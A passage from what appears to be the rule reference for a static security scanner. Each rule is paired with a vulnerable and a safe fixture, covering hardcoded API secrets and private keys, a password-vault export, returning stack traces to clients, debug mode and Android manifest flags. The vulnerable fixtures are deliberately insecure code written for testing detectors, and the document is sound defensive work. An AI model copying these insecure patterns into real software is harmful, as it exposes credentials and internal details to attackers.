- **Disable:** `disabledRules: ["SEC_FRAMEWORK_WORDPRESS_SALTS"]` (family flag: `frameworkSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/framework-wordpress-wp-config.vulnerable.php`](../src/lib/rules/fixtures/framework-wordpress-wp-config.vulnerable.php)):

```php
<?php
define( 'AUTH_KEY', '9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4o' );
define( 'AUTH_SALT', '7P5kM3qW1eR8tY6uI4oA2sD9fG1hJ3kL5mN7pQ9rS1tV3wX5zA' );
```

**Safe example** ([`src/lib/rules/fixtures/framework-wordpress-wp-config.safe.php`](../src/lib/rules/fixtures/framework-wordpress-wp-config.safe.php)):

```php
<?php
define( 'AUTH_KEY', 'put your unique phrase here' );
define( 'SECURE_AUTH_KEY', 'put your unique phrase here' );
define( 'LOGGED_IN_SALT', getenv('WP_LOGGED_IN_SALT') );
```

### SEC_SEARCH_MEILISEARCH_KEY

**Exposed Meilisearch Master/Admin or Search Key**

Detects Meilisearch master/admin keys (`HIGH`) and distinguishes search-only keys (`LOW`) across env files and SDK client configs.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_SEARCH_MEILISEARCH_KEY"]` (family flag: `brokerSearchRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/search-meilisearch.vulnerable.ts`](../src/lib/rules/fixtures/search-meilisearch.vulnerable.ts)):

```typescript
import { MeiliSearch } from "meilisearch";

export const adminClient = new MeiliSearch({
  host: "https://search.example.com",
  masterKey: "ms_master_9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC",
});

export const searchOnlyClient = new MeiliSearch({
  host: "https://search.example.com",
  searchKey: "ms_search_only_7P5kM3qW1eR8tY6uI4oA2sD9f",
});
```

**Safe example** ([`src/lib/rules/fixtures/search-meilisearch.safe.ts`](../src/lib/rules/fixtures/search-meilisearch.safe.ts)):

```typescript
import { MeiliSearch } from "meilisearch";

export const meiliClient = new MeiliSearch({
  host: "https://search.example.com",
  apiKey: process.env.MEILI_MASTER_KEY ?? "YOUR_MEILI_MASTER_KEY",
});

export const MEILISEARCH_HOST = "https://search.example.com";
```

### SEC_SEARCH_TYPESENSE_KEY

**Exposed Typesense Admin or Search-Only API Key**

Detects Typesense admin/bootstrap keys (`HIGH`) and reports search-only keys (`SearchClient`, `searchOnlyApiKey`, `TYPESENSE_SEARCH_KEY`) at lower severity (`LOW`).

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_SEARCH_TYPESENSE_KEY"]` (family flag: `brokerSearchRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/search-typesense.vulnerable.ts`](../src/lib/rules/fixtures/search-typesense.vulnerable.ts)):

```typescript
import Typesense from "typesense";

export const typesenseAdmin = new Typesense.Client({
  nodes: [{ host: "ts.example.com", port: 443, protocol: "https" }],
  adminApiKey: "ts_admin_live_9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ",
});

export const typesenseSearch = new Typesense.SearchClient({
  nodes: [{ host: "ts.example.com", port: 443, protocol: "https" }],
  searchOnlyApiKey: "ts_search_only_7P5kM3qW1eR8tY6uI4oA2sD",
});
```

**Safe example** ([`src/lib/rules/fixtures/search-typesense.safe.ts`](../src/lib/rules/fixtures/search-typesense.safe.ts)):

```typescript
import Typesense from "typesense";

export const typesenseClient = new Typesense.Client({
  nodes: [{ host: "ts.example.com", port: 443, protocol: "https" }],
  apiKey: process.env.TYPESENSE_API_KEY ?? "placeholder_typesense_key",
});

export const TYPESENSE_PORT = 443;
```

### SEC_AUTH_COGNITO_CLIENT_SECRET

**Exposed AWS Cognito App Client Secret**

Detects hardcoded AWS Cognito confidential App Client Secrets (`COGNITO_CLIENT_SECRET`, `cognito-idp` `ClientSecret`) while ignoring public `UserPoolId` and `ClientId` identifiers.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_AUTH_COGNITO_CLIENT_SECRET"]` (family flag: `authCmsSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/auth-cms-cognito.vulnerable.ts`](../src/lib/rules/fixtures/auth-cms-cognito.vulnerable.ts)):

```typescript
import {
  CognitoIdentityProviderClient,
  AdminInitiateAuthCommand,
} from "@aws-sdk/client-cognito-identity-provider";

const cognito = new CognitoIdentityProviderClient({ region: "us-east-1" });
export const COGNITO_CLIENT_SECRET = "c0gN1t0AppClientSecret9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC";
```

**Safe example** ([`src/lib/rules/fixtures/auth-cms-cognito.safe.ts`](../src/lib/rules/fixtures/auth-cms-cognito.safe.ts)):

```typescript
import { CognitoIdentityProviderClient } from "@aws-sdk/client-cognito-identity-provider";

export const cognitoConfig = {
  region: "us-east-1",
  userPoolId: "us-east-1_AbCdEf123",
  clientId: "7p9k2m4q6s8u0w2y4a6c8e0g2i",
  clientSecret: process.env.COGNITO_CLIENT_SECRET ?? "",
};
```

### SEC_AUTH_KEYCLOAK_CLIENT_SECRET

**Exposed Keycloak Client Secret**

Detects hardcoded Keycloak confidential client secrets (`KEYCLOAK_CLIENT_SECRET`, `keycloak.json` `credentials.secret`) while ignoring public realm/client IDs.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .json, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_AUTH_KEYCLOAK_CLIENT_SECRET"]` (family flag: `authCmsSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/auth-cms-keycloak.vulnerable.json`](../src/lib/rules/fixtures/auth-cms-keycloak.vulnerable.json)):

```json
{
  "realm": "prod-auth",
  "auth-server-url": "https://sso.example.com/auth",
  "resource": "billing-backend",
  "credentials": {
    "secret": "kc-9f8e7d6c-5b4a-3210-fedc-ba9876543210"
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/auth-cms-keycloak.safe.json`](../src/lib/rules/fixtures/auth-cms-keycloak.safe.json)):

```json
{
  "realm": "prod-auth",
  "auth-server-url": "https://sso.example.com/auth",
  "resource": "web-frontend",
  "public-client": true,
  "KEYCLOAK_CLIENT_SECRET": "YOUR_KEYCLOAK_CLIENT_SECRET"
}
```

### SEC_ONEPASSWORD_VAULT_EXPORT

**Committed 1Password 1PUX or CSV Vault Export**

Detects 1Password `.1pux` containers (`export.data` / `export.attributes`), unpacked `export.data` JSON, and 1Password CSV exports by structure and column headers regardless of filename, ignoring empty exports and allowlisted samples.

- **CWE:** `CWE-312`
- **Severity:** `CRITICAL`
- **Languages:** 1Password (*.1pux, *.csv)
- **Disable:** `disabledRules: ["SEC_ONEPASSWORD_VAULT_EXPORT"]` (family flag: `passwordManagerRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/password-manager-1password.vulnerable.csv`](../src/lib/rules/fixtures/password-manager-1password.vulnerable.csv)):

```csv
Title,Url,Username,Password,OTPAuth,Favorite,Archived,Tags,Notes
Production Admin,https://admin.acme.internal,admin@acme.internal,OnePass_VaultSecret_5kL9mP2xR8,,false,false,prod,Primary root credentials
```

**Safe example** ([`src/lib/rules/fixtures/password-manager.safe.json`](../src/lib/rules/fixtures/password-manager.safe.json)):

```json
{
  "encrypted": false,
  "folders": [],
  "items": []
}
```

### SEC_FIREBASE_ADMIN_SERVICE_ACCOUNT

**Exposed Firebase Admin SDK / GCP Service Account JSON File**

Detects Firebase Admin SDK and GCP service account JSON files by structure (`type: service_account` + `private_key`) as CRITICAL while ignoring public Firebase client configs.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** JSON (Firebase Admin SDK service_account)
- **Disable:** `disabledRules: ["SEC_FIREBASE_ADMIN_SERVICE_ACCOUNT"]` (family flag: `credentialFileRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/firebase-adminsdk.vulnerable.json`](../src/lib/rules/fixtures/firebase-adminsdk.vulnerable.json)):

```json
{
  "type": "service_account",
  "project_id": "acme-mobile-prod",
  "private_key_id": "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b",
  "private_key": "-----BEGIN PRIVATE KEY-----\nMIGTAgEAMBMGByqGSM49AgEGCCqGSM49AwEHBHkwdwIBAQQg9Q7wR5tY3uI1oP8a\nS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4oA2sD9fG1hJ3kL5mN7pQ9rS1tV3wX\n-----END PRIVATE KEY-----\n",
  "client_email": "firebase-adminsdk-abcde@acme-mobile-prod.iam.gserviceaccount.com",
  "client_id": "112233445566778899001",
  "token_uri": "https://oauth2.googleapis.com/token"
}
```

**Safe example** ([`src/lib/rules/fixtures/firebase-client-config.safe.json`](../src/lib/rules/fixtures/firebase-client-config.safe.json)):

```json
{
  "apiKey": "AIzaSyPublicFirebaseWebConfigKeyForTestingOnly",
  "authDomain": "acme-mobile-prod.firebaseapp.com",
  "projectId": "acme-mobile-prod",
  "storageBucket": "acme-mobile-prod.appspot.com",
  "messagingSenderId": "123456789012",
  "appId": "1:123456789012:web:abcdef1234567890"
}
```

### SEC_CMS_CONTENTFUL_MANAGEMENT_TOKEN

**Exposed Contentful Management API Token**

Detects Contentful Content Management API tokens (`CFPAT-*`, `CONTENTFUL_MANAGEMENT_TOKEN`) while skipping read-only Content Delivery (`CDA`) and Preview (`CPA`) tokens.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_CMS_CONTENTFUL_MANAGEMENT_TOKEN"]` (family flag: `authCmsSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/auth-cms-contentful.vulnerable.ts`](../src/lib/rules/fixtures/auth-cms-contentful.vulnerable.ts)):

```typescript
import { createClient } from "contentful-management";

export const managementClient = createClient({
  accessToken: "CFPAT-9wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4o",
});
```

**Safe example** ([`src/lib/rules/fixtures/auth-cms-contentful.safe.ts`](../src/lib/rules/fixtures/auth-cms-contentful.safe.ts)):

```typescript
import { createClient } from "contentful";

export const deliveryClient = createClient({
  space: "sp4c3IdPublic1234",
  accessToken: process.env.CONTENTFUL_DELIVERY_TOKEN ?? "placeholder_delivery_token",
});

export const CONTENTFUL_CDA_TOKEN = "cda_readonly_delivery_token_example_9988776655";
export const CONTENTFUL_PREVIEW_TOKEN = "cpa_preview_delivery_token_example_9988776655";
```

### SEC_EXCHANGE_COINBASE_CREDENTIALS

**Exposed Coinbase API Key or Secret**

Detects hardcoded Coinbase API keys, CDP key paths (organizations/uuid/apiKeys/uuid), EC private keys, and secrets (`COINBASE_API_KEY`, `COINBASE_API_SECRET`, `CB_ACCESS_KEY`, `@coinbase/coinbase-sdk`). Flags key+secret pairs as `CRITICAL`, key-only matches as `MEDIUM`, masks values, and recommends IP allowlisting and withdrawal permission checks.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Languages & Env/Config Files (.env, .py, .ts, .js, .json, .yaml)
- **Disable:** `disabledRules: ["SEC_EXCHANGE_COINBASE_CREDENTIALS"]` (family flag: `cryptoExchangeRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/crypto-exchange-coinbase.vulnerable.ts`](../src/lib/rules/fixtures/crypto-exchange-coinbase.vulnerable.ts)):

```typescript
import { RESTClient } from "@coinbase/coinbase-sdk";

export const coinbaseClient = new RESTClient({
  apiKey:
    "organizations/11111111-2222-3333-4444-555555555555/apiKeys/66666666-7777-8888-9999-aaaaaaaaaaaa",
  apiSecret: "cbAdvSecLive9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4o",
});
```

**Safe example** ([`src/lib/rules/fixtures/crypto-exchange-coinbase.safe.ts`](../src/lib/rules/fixtures/crypto-exchange-coinbase.safe.ts)):

```typescript
import { RESTClient } from "@coinbase/coinbase-sdk";

export const coinbaseClient = new RESTClient({
  apiKey: process.env.COINBASE_API_KEY ?? "YOUR_COINBASE_API_KEY",
  apiSecret: process.env.COINBASE_API_SECRET ?? "placeholder_coinbase_secret",
});

export const COINBASE_PUBLIC_ASSET = "BTC-USD";
```

### SEC_CMS_SANITY_TOKEN

**Exposed Sanity Write/Management API Token**

Detects Sanity write/editor API tokens (`sk*`, `SANITY_API_TOKEN`) while ignoring public `projectId`/`dataset` metadata and read-only tokens.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_CMS_SANITY_TOKEN"]` (family flag: `authCmsSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/auth-cms-sanity.vulnerable.ts`](../src/lib/rules/fixtures/auth-cms-sanity.vulnerable.ts)):

```typescript
import { createClient } from "@sanity/client";

export const sanityWriteClient = createClient({
  projectId: "abc12345",
  dataset: "production",
  useCdn: false,
  token:
    "sk9wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4o9wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4o9wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4o9wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3",
});
```

**Safe example** ([`src/lib/rules/fixtures/auth-cms-sanity.safe.ts`](../src/lib/rules/fixtures/auth-cms-sanity.safe.ts)):

```typescript
import { createClient } from "@sanity/client";

export const sanityPublicClient = createClient({
  projectId: "abc12345",
  dataset: "production",
  useCdn: true,
  token: process.env.SANITY_API_TOKEN ?? "placeholder_sanity_token",
});

export const NEXT_PUBLIC_SANITY_DATASET = "production";
export const SANITY_READ_TOKEN = "viewer_only_cdn_read_token_placeholder_123456";
```

### SEC_CMS_STRAPI_API_TOKEN

**Exposed Strapi API Token**

Detects Strapi API and admin tokens (`STRAPI_API_TOKEN`, `STRAPI_ADMIN_TOKEN`) while skipping public URLs and read-only/delivery keys.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_CMS_STRAPI_API_TOKEN"]` (family flag: `authCmsSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/auth-cms-strapi.vulnerable.env`](../src/lib/rules/fixtures/auth-cms-strapi.vulnerable.env)):

```dotenv
STRAPI_API_TOKEN=9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b
```

**Safe example** ([`src/lib/rules/fixtures/auth-cms-strapi.safe.env`](../src/lib/rules/fixtures/auth-cms-strapi.safe.env)):

```dotenv
NEXT_PUBLIC_STRAPI_URL=https://cms.example.com
STRAPI_API_TOKEN=${STRAPI_API_TOKEN}
STRAPI_DELIVERY_TOKEN=delivery_readonly_placeholder_9988776655
STRAPI_READ_ONLY_TOKEN=your_strapi_readonly_token_placeholder
```

### SEC_EXCHANGE_KRAKEN_CREDENTIALS

**Exposed Kraken API Key or Private Secret**

Detects hardcoded Kraken API keys and base64 private keys (`KRAKEN_API_KEY`, `KRAKEN_API_SECRET`, `KRAKEN_PRIVATE_KEY`, `krakenex`, `ccxt.kraken`). Flags key+secret pairs as `CRITICAL`, key-only matches as `MEDIUM`, masks values, and recommends IP allowlisting and withdrawal permission checks.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Languages & Env/Config Files (.env, .py, .ts, .js, .json, .yaml)
- **Disable:** `disabledRules: ["SEC_EXCHANGE_KRAKEN_CREDENTIALS"]` (family flag: `cryptoExchangeRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/crypto-exchange-kraken.vulnerable.py`](../src/lib/rules/fixtures/crypto-exchange-kraken.vulnerable.py)):

```python
import krakenex

KRAKEN_API_KEY = "kRkN8pQ2mV5xZ9bC4fH7jL1nP3rT6vX8zA2cE4gI6kM8oQ0sU2wY4aC6eG"
KRAKEN_API_SECRET = "KrAkEnPrIvAtE9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4oP2aS9dF7gH5jK3lZ1xC=="

client = krakenex.API(key=KRAKEN_API_KEY, secret=KRAKEN_API_SECRET)
```

**Safe example** ([`src/lib/rules/fixtures/crypto-exchange-kraken.safe.py`](../src/lib/rules/fixtures/crypto-exchange-kraken.safe.py)):

```python
import os
import krakenex

KRAKEN_API_KEY = os.getenv("KRAKEN_API_KEY", "your_kraken_api_key_placeholder")
KRAKEN_API_SECRET = os.environ.get("KRAKEN_API_SECRET", "placeholder_kraken_secret")

client = krakenex.API(key=KRAKEN_API_KEY, secret=KRAKEN_API_SECRET)
```

### SEC_ANDROID_MANIFEST_CLEARTEXT_TRAFFIC

**AndroidManifest Cleartext Traffic Enabled**

Flags `&lt;application android:usesCleartextTraffic="true"&gt;` in `AndroidManifest.xml` (downgraded to `LOW` in debug/test source sets) and recommends enforcing HTTPS via `android:usesCleartextTraffic="false"` and `android:networkSecurityConfig`.

- **CWE:** `CWE-319`
- **Severity:** `HIGH`
- **Languages:** AndroidManifest.xml
- **Disable:** `disabledRules: ["SEC_ANDROID_MANIFEST_CLEARTEXT_TRAFFIC"]` (family flag: `androidManifestRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/android-manifest-cleartext.vulnerable.xml`](../src/lib/rules/fixtures/android-manifest-cleartext.vulnerable.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application
    android:name=".App"
    android:allowBackup="false"
    android:usesCleartextTraffic="true" />
</manifest>
```

**Safe example** ([`src/lib/rules/fixtures/android-manifest-cleartext.safe.xml`](../src/lib/rules/fixtures/android-manifest-cleartext.safe.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application
    android:name=".App"
    android:allowBackup="false"
    android:usesCleartextTraffic="false"
    android:networkSecurityConfig="@xml/network_security_config" />
</manifest>
```

## Error Handling & Debug Exposure

### SEC_ERROR_STACK_EXPOSURE

**Stack Trace Exposure in HTTP Response**

Flags HTTP responses returning err.stack or traceback.format_exc() directly to API callers.

- **CWE:** `CWE-209`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, FastAPI)
- **Disable:** `disabledRules: ["SEC_ERROR_STACK_EXPOSURE"]` (family flag: `errorStackDebugRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/error-exposure-express.vulnerable.ts`](../src/lib/rules/fixtures/error-exposure-express.vulnerable.ts)):

```ts
import express, { Request, Response, NextFunction } from "express";

const app = express();

// Vulnerable 1: Exposing err.stack in HTTP response
app.get("/user/:id", async (req: Request, res: Response) => {
  try {
    throw new Error("User lookup failed: record missing");
  } catch (err: any) {
    res.status(500).json({ error: "Failed", stack: err.stack });
  }
});

// Vulnerable 2: Returning raw exception object directly to client
app.post("/checkout", (req: Request, res: Response) => {
  try {
    throw new TypeError("Payment gateway failed to initialize");
  } catch (err) {
    res.status(500).send(err);
  }
});

// Vulnerable 3: Returning raw database error to client
app.get("/items", (req: Request, res: Response) => {
... (truncated; see src/lib/rules/fixtures/error-exposure-express.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/error-exposure-express.safe.ts`](../src/lib/rules/fixtures/error-exposure-express.safe.ts)):

```ts
import express, { Request, Response, NextFunction } from "express";
import crypto from "crypto";

const app = express();
const logger = console;

// Safe 1: Logging error details server-side and returning generic error message with error ID
app.get("/user/:id", async (req: Request, res: Response) => {
  const errorId = crypto.randomUUID();
  try {
    throw new Error("User lookup failed: record missing");
  } catch (err: any) {
    logger.error("User lookup failed", { errorId, stack: err.stack });
    res.status(500).json({
      message: "Internal Server Error",
      errorId,
    });
  }
});

// Safe 2: Server-side logging of exception object, returning opaque message
app.post("/checkout", (req: Request, res: Response) => {
  const errorId = crypto.randomUUID();
  try {
... (truncated; see src/lib/rules/fixtures/error-exposure-express.safe.ts)
```

### SEC_ERROR_EXCEPTION_EXPOSURE

**Raw Exception Details Returned to Client**

Flags HTTP responses serializing raw exception objects or str(exc) / err.message payloads directly to clients.

- **CWE:** `CWE-209`
- **Severity:** `MEDIUM`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, FastAPI)
- **Disable:** `disabledRules: ["SEC_ERROR_EXCEPTION_EXPOSURE"]` (family flag: `errorStackDebugRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/error-exposure-fastapi.vulnerable.py`](../src/lib/rules/fixtures/error-exposure-fastapi.vulnerable.py)):

```python
import uuid
import logging
from fastapi import FastAPI, HTTPException
import traceback

app = FastAPI()
logger = logging.getLogger("fastapi")

# Vulnerable 1: HTTPException detail contains traceback.format_exc()
@app.get("/items/{item_id}")
async def read_item(item_id: str):
    try:
        raise KeyError("Item lookup error")
    except Exception:
        raise HTTPException(status_code=500, detail=traceback.format_exc())

# Vulnerable 2: HTTPException detail contains raw str(e)
@app.post("/items")
async def create_item():
    try:
        raise RuntimeError("DB connection pool exhausted")
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))
```

**Safe example** ([`src/lib/rules/fixtures/error-exposure-fastapi.safe.py`](../src/lib/rules/fixtures/error-exposure-fastapi.safe.py)):

```python
import uuid
import logging
from fastapi import FastAPI, HTTPException

app = FastAPI()
logger = logging.getLogger("fastapi")

# Safe 1: Server-side logging with generic detail and error ID
@app.get("/items/{item_id}")
async def read_item(item_id: str):
    error_id = str(uuid.uuid4())
    try:
        raise KeyError("Item lookup error")
    except Exception as e:
        logger.exception("Failed to read item", extra={"error_id": error_id})
        raise HTTPException(
            status_code=500,
            detail=f"An unexpected error occurred. Reference ID: {error_id}"
        )

# Safe 2: Generic error response without raw exception exposure
@app.post("/items")
async def create_item():
    error_id = str(uuid.uuid4())
... (truncated; see src/lib/rules/fixtures/error-exposure-fastapi.safe.py)
```

### SEC_ERROR_DB_EXPOSURE

**Database / SQL Error Detail Exposure**

Detects raw SQL / ORM / database error messages returned in HTTP responses.

- **CWE:** `CWE-209`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, FastAPI)
- **Disable:** `disabledRules: ["SEC_ERROR_DB_EXPOSURE"]` (family flag: `errorStackDebugRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/error-exposure-flask.vulnerable.py`](../src/lib/rules/fixtures/error-exposure-flask.vulnerable.py)):

```python
import traceback
import uuid
import logging
from flask import Flask, jsonify, request, Response

app = Flask(__name__)
logger = logging.getLogger(__name__)

# Vulnerable 1: Exposing traceback.format_exc() in HTTP response
@app.route("/api/data", methods=["GET"])
def get_data():
    try:
        raise ValueError("Invalid internal state requested")
    except Exception:
        return jsonify({"trace": traceback.format_exc()}), 500

# Vulnerable 2: Returning str(e) exception message directly to client
@app.route("/api/process", methods=["POST"])
def process_data():
    try:
        raise RuntimeError("Internal crypto engine faulted")
    except Exception as e:
        return jsonify(error=str(e)), 500

... (truncated; see src/lib/rules/fixtures/error-exposure-flask.vulnerable.py)
```

**Safe example** ([`src/lib/rules/fixtures/error-exposure-flask.safe.py`](../src/lib/rules/fixtures/error-exposure-flask.safe.py)):

```python
import uuid
import logging
import os
from flask import Flask, jsonify, request

app = Flask(__name__)
logger = logging.getLogger(__name__)

# Safe 1: Server-side traceback logging with opaque error ID return
@app.route("/api/data", methods=["GET"])
def get_data():
    error_id = str(uuid.uuid4())
    try:
        raise ValueError("Invalid internal state requested")
    except Exception:
        logger.exception("Data lookup failed", extra={"error_id": error_id})
        return jsonify({
            "message": "Internal Server Error",
            "error_id": error_id
        }), 500

# Safe 2: Server-side logging without returning str(e)
@app.route("/api/process", methods=["POST"])
def process_data():
... (truncated; see src/lib/rules/fixtures/error-exposure-flask.safe.py)
```

### SEC_DEBUG_MODE_ENABLED

**Production Debug Mode Enabled**

Detects debug=True or DEBUG=True enabled in non-test application code or server entrypoints.

- **CWE:** `CWE-489`
- **Severity:** `HIGH`
- **Languages:** Python (Flask, Django, FastAPI), JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_DEBUG_MODE_ENABLED"]` (family flag: `errorStackDebugRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/error-exposure-flask.vulnerable.py`](../src/lib/rules/fixtures/error-exposure-flask.vulnerable.py)):

```python
import traceback
import uuid
import logging
from flask import Flask, jsonify, request, Response

app = Flask(__name__)
logger = logging.getLogger(__name__)

# Vulnerable 1: Exposing traceback.format_exc() in HTTP response
@app.route("/api/data", methods=["GET"])
def get_data():
    try:
        raise ValueError("Invalid internal state requested")
    except Exception:
        return jsonify({"trace": traceback.format_exc()}), 500

# Vulnerable 2: Returning str(e) exception message directly to client
@app.route("/api/process", methods=["POST"])
def process_data():
    try:
        raise RuntimeError("Internal crypto engine faulted")
    except Exception as e:
        return jsonify(error=str(e)), 500

... (truncated; see src/lib/rules/fixtures/error-exposure-flask.vulnerable.py)
```

**Safe example** ([`src/lib/rules/fixtures/error-exposure-flask.safe.py`](../src/lib/rules/fixtures/error-exposure-flask.safe.py)):

```python
import uuid
import logging
import os
from flask import Flask, jsonify, request

app = Flask(__name__)
logger = logging.getLogger(__name__)

# Safe 1: Server-side traceback logging with opaque error ID return
@app.route("/api/data", methods=["GET"])
def get_data():
    error_id = str(uuid.uuid4())
    try:
        raise ValueError("Invalid internal state requested")
    except Exception:
        logger.exception("Data lookup failed", extra={"error_id": error_id})
        return jsonify({
            "message": "Internal Server Error",
            "error_id": error_id
        }), 500

# Safe 2: Server-side logging without returning str(e)
@app.route("/api/process", methods=["POST"])
def process_data():
... (truncated; see src/lib/rules/fixtures/error-exposure-flask.safe.py)
```

### SEC_WEBSERVER_VERSION_DISCLOSURE

**Web Server Version Disclosure**

Flags `server_tokens on;` or missing `server_tokens off;` in nginx and non-`Prod` `ServerTokens` / active `ServerSignature` in Apache.

- **CWE:** `CWE-200`
- **Severity:** `MEDIUM`
- **Languages:** Nginx, Apache (.conf, .htaccess)
- **Disable:** `disabledRules: ["SEC_WEBSERVER_VERSION_DISCLOSURE"]` (family flag: `webserverRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/webserver-apache.vulnerable.conf`](../src/lib/rules/fixtures/webserver-apache.vulnerable.conf)):

```apache
<VirtualHost *:443>
    ServerName app.example.com
    DocumentRoot /var/www/html

    SSLEngine on
    SSLProtocol all -SSLv2 -SSLv3
    SSLCipherSuite HIGH:RC4:3DES:MD5:!aNULL

    ServerTokens Full
    ServerSignature On

    <Directory /var/www/html/uploads>
        Options +Indexes +FollowSymLinks
    </Directory>

    RemoteIPHeader X-Forwarded-For
    ProxyPass /api http://127.0.0.1:8080/
</VirtualHost>
```

**Safe example** ([`src/lib/rules/fixtures/webserver-apache.safe.conf`](../src/lib/rules/fixtures/webserver-apache.safe.conf)):

```apache
<VirtualHost *:443>
    ServerName app.example.com
    DocumentRoot /var/www/html

    SSLEngine on
    SSLProtocol -all +TLSv1.2 +TLSv1.3
    SSLCipherSuite ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384
    SSLHonorCipherOrder on

    ServerTokens Prod
    ServerSignature Off

    Header always set X-Content-Type-Options "nosniff"
    Header always set X-Frame-Options "DENY"
    Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains"

    <Directory /var/www/html/uploads>
        Options -Indexes +FollowSymLinks
    </Directory>

    RemoteIPHeader X-Forwarded-For
    RemoteIPTrustedProxy 10.0.0.0/8 172.16.0.0/12
    ProxyPass /api http://127.0.0.1:8080/
</VirtualHost>
```

### SEC_ANDROID_MANIFEST_DEBUGGABLE

**AndroidManifest Debuggable Application Enabled**

Flags `&lt;application android:debuggable="true"&gt;` in `AndroidManifest.xml` (downgraded to `LOW` in debug/test source sets) and recommends removing it so release APKs/AABs remain non-debuggable.

- **CWE:** `CWE-489`
- **Severity:** `HIGH`
- **Languages:** AndroidManifest.xml
- **Disable:** `disabledRules: ["SEC_ANDROID_MANIFEST_DEBUGGABLE"]` (family flag: `androidManifestRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/android-manifest-debuggable.vulnerable.xml`](../src/lib/rules/fixtures/android-manifest-debuggable.vulnerable.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application
    android:name=".App"
    android:debuggable="true"
    android:allowBackup="false" />
</manifest>
```

**Safe example** ([`src/lib/rules/fixtures/android-manifest-debuggable.safe.xml`](../src/lib/rules/fixtures/android-manifest-debuggable.safe.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application
    android:name=".App"
    android:allowBackup="false" />
</manifest>
```

## Dangerous Language Patterns

### SEC_PY_TLS_VERIFY_DISABLED

**Python TLS verification disabled**

Disabling TLS certificate validation (verify=False) allows man-in-the-middle (MITM) attacks and credential theft.

- **CWE:** `CWE-295`
